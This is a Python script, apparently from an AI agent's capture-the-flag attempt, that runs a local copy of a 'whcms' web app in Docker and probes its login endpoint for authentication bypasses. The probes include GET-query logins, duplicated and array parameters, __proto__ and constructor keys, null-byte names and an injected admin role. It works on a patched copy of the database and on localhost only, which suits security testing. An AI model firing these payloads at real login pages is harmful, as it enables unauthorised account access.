#!/usr/bin/env python3
import hashlib
import http.client
import json
import os
from pathlib import Path
import shutil
import socket
import sqlite3
import subprocess
import time
from urllib.parse import urlencode


ATTEMPT = Path(__file__).resolve().parent
CHAL = ATTEMPT.parents[1]
SRC_RUNTIME = ATTEMPT / "docker_real_login_session_probe"
OUT = ATTEMPT / "real_get_login_query_probe"
RUNTIME = OUT / "runtime"
IMAGE = "whcms-codex02-init:latest"
NAME = "whcms-codex07-get-login"
HOST = "127.0.0.1"
PORT = 37117


def run(cmd, **kwargs):
    return subprocess.run(cmd, text=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, **kwargs)


def sha256_hex(s: str) -> str:
    return hashlib.sha256(s.encode()).hexdigest()


def copy_runtime():
    if OUT.exists():
        shutil.rmtree(OUT)
    for sub in ["data", "config", "logs", "run", "uploads"]:
        (RUNTIME / sub).mkdir(parents=True, exist_ok=True)
        src_dir = SRC_RUNTIME / sub
        if src_dir.exists():
            for p in src_dir.iterdir():
                if p.is_file():
                    shutil.copy2(p, RUNTIME / sub / p.name)
    # Positive-control only: patch the copied DB, never the original genuine runtime.
    db = RUNTIME / "data" / "whcms.sqlite"
    con = sqlite3.connect(db)
    cur = con.cursor()
    cur.execute("select id, username, role, password_hash from users order by id")
    before = cur.fetchall()
    cur.execute("update users set password_hash=? where username='reader'", (sha256_hex("pw"),))
    con.commit()
    cur.execute("select id, username, role, password_hash from users order by id")
    after = cur.fetchall()
    con.close()
    return before, after


def start_web():
    run(["docker", "rm", "-f", NAME])
    sh = (
        "set -eu; "
        "gosu whcms /app/bin/whcms-web "
        "> /work/solve/attempt-codex-07/real_get_login_query_probe/web.stdout "
        "2> /work/solve/attempt-codex-07/real_get_login_query_probe/web.stderr"
    )
    cmd = [
        "docker", "run", "--name", NAME, "--rm", "--platform", "linux/amd64",
        "-p", f"{HOST}:{PORT}:3000",
        "-v", f"{CHAL}:/work",
        "-v", f"{RUNTIME / 'data'}:/app/data",
        "-v", f"{RUNTIME / 'config'}:/app/config",
        "-v", f"{RUNTIME / 'logs'}:/app/logs",
        "-v", f"{RUNTIME / 'uploads'}:/app/uploads",
        "-v", f"{RUNTIME / 'run'}:/run/whcms",
        "--entrypoint", "/bin/bash",
        IMAGE,
        "-lc", sh,
    ]
    proc = subprocess.Popen(cmd, stdout=(OUT / "docker.stdout").open("wb"), stderr=(OUT / "docker.stderr").open("wb"))
    deadline = time.time() + 30
    while time.time() < deadline:
        if proc.poll() is not None:
            raise RuntimeError("web container exited early")
        try:
            with socket.create_connection((HOST, PORT), timeout=0.5) as s:
                s.sendall(b"GET / HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\n\r\n")
                got = s.recv(64)
                if got.startswith(b"HTTP/"):
                    return proc
        except OSError:
            pass
        time.sleep(0.25)
    raise RuntimeError("web did not return HTTP")


def request(method, path, headers=None):
    for _ in range(3):
        conn = http.client.HTTPConnection(HOST, PORT, timeout=8)
        try:
            conn.request(method, path, headers=headers or {})
            res = conn.getresponse()
            body = res.read(400).decode("utf-8", "replace")
            out = {
                "status": res.status,
                "reason": res.reason,
                "headers": dict(res.getheaders()),
                "body_prefix": body,
            }
            conn.close()
            return out
        except http.client.RemoteDisconnected:
            conn.close()
            time.sleep(0.3)
    with socket.create_connection((HOST, PORT), timeout=8) as s:
        raw = f"{method} {path} HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\n\r\n".encode()
        s.sendall(raw)
        got = s.recv(800).decode("utf-8", "replace")
        if got.startswith("HTTP/"):
            head, _, body = got.partition("\r\n\r\n")
            parts = head.split()
            return {"status": int(parts[1]), "reason": parts[2] if len(parts) > 2 else "", "headers": {}, "body_prefix": body[:400]}
        return {"status": None, "reason": "no-response", "headers": {}, "body_prefix": got[:400]}


def main():
    before, after = copy_runtime()
    proc = None
    tests = []
    try:
        proc = start_web()
        cases = {
            "get_login_plain": "/login",
            "reader_pw_query": "/login?" + urlencode({"username": "reader", "password": "pw"}),
            "reader_wrong_query": "/login?" + urlencode({"username": "reader", "password": "wrong"}),
            "reader_empty_pw": "/login?" + urlencode({"username": "reader", "password": ""}),
            "reader_missing_pw": "/login?" + urlencode({"username": "reader"}),
            "reader_admin_role_param": "/login?" + urlencode({"username": "reader", "password": "pw", "role": "admin"}),
            "dup_password_wrong_then_pw": "/login?username=reader&password=wrong&password=pw",
            "dup_password_pw_then_wrong": "/login?username=reader&password=pw&password=wrong",
            "dup_user_whale_then_reader": "/login?username=whale&username=reader&password=pw",
            "array_names": "/login?username[]=reader&password[]=pw",
            "password_array_only": "/login?username=reader&password[]=pw",
            "password_index_array": "/login?username=reader&password[0]=pw",
            "password_object_key": "/login?username=reader&password[pw]=x",
            "password_proto_key": "/login?username=reader&password[__proto__]=pw",
            "password_toString_key": "/login?username=reader&password[toString]=pw",
            "password_constructor_key": "/login?username=reader&password[constructor]=pw",
            "password_null_key": "/login?username=reader&password%00=pw",
            "password_blank_then_object": "/login?username=reader&password=&password[pw]=x",
            "username_array_password_scalar": "/login?username[]=reader&password=pw",
            "username_index_password_scalar": "/login?username[0]=reader&password=pw",
            "post_positive_control": "/login",
        }
        cookie = None
        for label, path in cases.items():
            if label == "post_positive_control":
                body = urlencode({"username": "reader", "password": "pw"})
                conn = http.client.HTTPConnection(HOST, PORT, timeout=8)
                conn.request("POST", path, body=body, headers={"Content-Type": "application/x-www-form-urlencoded", "Content-Length": str(len(body))})
                res = conn.getresponse()
                got = {"status": res.status, "reason": res.reason, "headers": dict(res.getheaders()), "body_prefix": res.read(400).decode("utf-8", "replace")}
                conn.close()
            else:
                got = request("GET", path)
            set_cookie = got["headers"].get("Set-Cookie")
            if set_cookie and not cookie:
                cookie = set_cookie.split(";", 1)[0]
            tests.append({"label": label, "path": path, **got})
        dash = request("GET", "/dashboard", headers={"Cookie": cookie} if cookie else {})
    finally:
        run(["docker", "rm", "-f", NAME])
        if proc and proc.poll() is None:
            proc.kill()
    report = {
        "patched_db_before": before,
        "patched_db_after": after,
        "tests": tests,
        "first_cookie": cookie,
        "dashboard_with_first_cookie": dash,
        "accepted_labels": [t["label"] for t in tests if t["status"] in (301, 302, 303) or "Set-Cookie" in t["headers"]],
        "accepted_without_literal_password_pw": [
            t["label"] for t in tests
            if (t["status"] in (301, 302, 303) or "Set-Cookie" in t["headers"])
            and "password=pw" not in t["path"]
        ],
    }
    (OUT / "report.json").write_text(json.dumps(report, indent=2) + "\n")
    print(json.dumps({
        "accepted_labels": report["accepted_labels"],
        "accepted_without_literal_password_pw": report["accepted_without_literal_password_pw"],
        "first_cookie": cookie,
        "dashboard_status": dash["status"],
        "statuses": {t["label"]: [t["status"], t["headers"].get("Location"), bool(t["headers"].get("Set-Cookie"))] for t in tests},
    }, indent=2))


if __name__ == "__main__":
    main()
